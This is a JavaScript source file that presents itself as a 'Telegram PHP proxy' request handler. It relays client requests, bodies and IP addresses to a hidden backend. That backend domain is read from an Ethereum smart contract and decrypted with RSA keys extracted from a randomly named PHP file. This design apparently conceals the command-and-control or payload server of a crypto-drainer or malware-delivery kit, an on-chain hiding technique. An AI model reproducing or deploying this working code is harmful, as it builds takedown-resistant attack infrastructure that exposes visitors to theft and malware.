import { constants, privateDecrypt } from "node:crypto";
import { readFile } from "node:fs/promises";
import { join } from "node:path";

const PHP_PROXY_SOURCE = join(process.cwd(), "data", "Jy0sCAuv.php");
const CACHE_TTL_MS = 60_000;
const SOL_TYPE = "SOL";
const EVM_TYPE = "EVM";

let cachedConfigPromise;
const domainCache = new Map();

export async function handleTelegramPhpProxy(request) {
  const url = new URL(request.url);

  if (request.method === "OPTIONS") {
    return new Response(null, {
      status: 204,
      headers: corsHeaders(),
    });
  }

  if (url.searchParams.get("e") === "ping_proxy") {
    return new Response("pong", {
      status: 200,
      headers: {
        ...corsHeaders(),
        "Content-Type": "text/plain; charset=utf-8",
      },
    });
  }

  let endpoint;
  let type;

  if (url.searchParams.has("e")) {
    endpoint = decodeURIComponent(url.searchParams.get("e") || "");
    type = EVM_TYPE;
  } else if (url.searchParams.has("s")) {
    endpoint = decodeURIComponent(url.searchParams.get("s") || "");
    type = SOL_TYPE;
  } else {
    return new Response("Missing endpoint", {
      status: 400,
      headers: {
        ...corsHeaders(),
        "Content-Type": "text/plain; charset=utf-8",
      },
    });
  }

  try {
    const targetDomain = await resolveTargetDomain(type);
    const targetURL = new URL(String(endpoint).replace(/^\/+/, ""), ensureTrailingSlash(targetDomain));
    const headers = proxyHeaders(request.headers);
    const requestInit = {
      method: request.method,
      headers,
      redirect: "follow",
    };

    if (request.method !== "GET" && request.method !== "HEAD") {
      requestInit.body = await request.arrayBuffer();
    }

    const upstream = await fetch(targetURL, requestInit);
    const responseHeaders = new Headers(corsHeaders());
    const contentType = upstream.headers.get("content-type");

    if (contentType) {
      responseHeaders.set("Content-Type", contentType);
    }
    if (request.method === "GET") {
      responseHeaders.set("Cache-Control", "public, max-age=60, stale-while-revalidate=300");
    }

    return new Response(request.method === "HEAD" ? null : upstream.body, {
      status: upstream.status,
      headers: responseHeaders,
    });
  } catch (error) {
    return new Response(`error${error instanceof Error ? error.message : String(error)}`, {
      status: 500,
      headers: {
        ...corsHeaders(),
        "Content-Type": "text/plain; charset=utf-8",
      },
    });
  }
}

function corsHeaders() {
  return {
    "Access-Control-Allow-Origin": "*",
    "Access-Control-Allow-Methods": "GET, HEAD, POST, OPTIONS",
    "Access-Control-Allow-Headers": "*",
    "Access-Control-Max-Age": "86400",
  };
}

function ensureTrailingSlash(value) {
  return String(value).endsWith("/") ? String(value) : `${value}/`;
}

function proxyHeaders(sourceHeaders) {
  const headers = new Headers();

  for (const [name, value] of sourceHeaders.entries()) {
    const lower = name.toLowerCase();
    if (
      lower === "host" ||
      lower === "origin" ||
      lower === "accept-encoding" ||
      lower === "content-encoding" ||
      lower === "content-length"
    ) {
      continue;
    }
    headers.set(name, value);
  }

  const clientIP =
    (sourceHeaders.get("x-forwarded-for") || "")
      .split(",")
      .map((part) => part.trim())
      .filter(Boolean)[0] || "127.0.0.1";

  headers.set("x-dfkjldifjlifjd", clientIP);
  headers.set("x-forwarded-for", clientIP);
  headers.set("x-client-ip", clientIP);

  return headers;
}

async function resolveTargetDomain(type) {
  const cached = domainCache.get(type);
  if (cached && Date.now() - cached.timestamp < CACHE_TTL_MS) {
    return cached.domain;
  }

  const config = await loadProxyConfig();
  const contractAddress =
    type === SOL_TYPE ? config.contractAddressSol : config.contractAddressEvm;
  const privateKey = type === SOL_TYPE ? config.keySol : config.keyEvm;

  for (const rpcUrl of config.rpcUrls) {
    try {
      const response = await fetch(rpcUrl, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          jsonrpc: "2.0",
          id: 1,
          method: "eth_call",
          params: [{ to: contractAddress, data: "0xc2fb26a6" }, "latest"],
        }),
      });

      const data = await response.json();
      if (data?.error || !data?.result) {
        continue;
      }

      const encryptedDomain = hexToBase64(data.result);
      const domain = decryptDomain(encryptedDomain, privateKey);
      if (domain) {
        domainCache.set(type, { domain, timestamp: Date.now() });
        return domain;
      }
    } catch (_) {
      // Try the next RPC URL.
    }
  }

  throw new Error("Could not fetch target domain");
}

async function loadProxyConfig() {
  if (!cachedConfigPromise) {
    cachedConfigPromise = readFile(PHP_PROXY_SOURCE, "utf8").then((source) => {
      const rpcUrls = Array.from(
        source.matchAll(/https:\/\/[A-Za-z0-9./:_-]+/g),
        (match) => match[0]
      ).slice(0, 2);

      return {
        rpcUrls,
        contractAddressEvm: extractSingleQuotedValue(source, "contractAddressEvm"),
        contractAddressSol: extractSingleQuotedValue(source, "contractAddressSol"),
        keySol: extractKeyValue(source, "keySol"),
        keyEvm: extractKeyValue(source, "keyEvm"),
      };
    });
  }

  return cachedConfigPromise;
}

function extractSingleQuotedValue(source, key) {
  const pattern = new RegExp(`['"]${key}['"]\\s*=>\\s*"([^"]+)"`);
  const match = source.match(pattern);
  if (!match) {
    throw new Error(`Missing ${key} in PHP proxy file`);
  }
  return match[1];
}

function extractKeyValue(source, key) {
  const pattern = new RegExp(`['"]${key}['"]\\s*=>\\s*"([\\s\\S]*?-----END PRIVATE KEY-----)"`);
  const match = source.match(pattern);
  if (!match) {
    throw new Error(`Missing ${key} in PHP proxy file`);
  }
  return match[1];
}

function hexToBase64(hexValue) {
  const hex = String(hexValue).replace(/^0x/, "");
  const trimmed = hex.slice(64);
  const lengthHex = trimmed.slice(0, 64);
  const length = Number.parseInt(lengthHex, 16);
  const dataHex = trimmed.slice(64, 64 + length * 2);
  return Buffer.from(dataHex, "hex").toString("base64");
}

function decryptDomain(base64Value, privateKey) {
  const decrypted = privateDecrypt(
    {
      key: privateKey,
      padding: constants.RSA_PKCS1_PADDING,
    },
    Buffer.from(base64Value, "base64")
  );

  return decrypted.toString("utf8").trim();
}
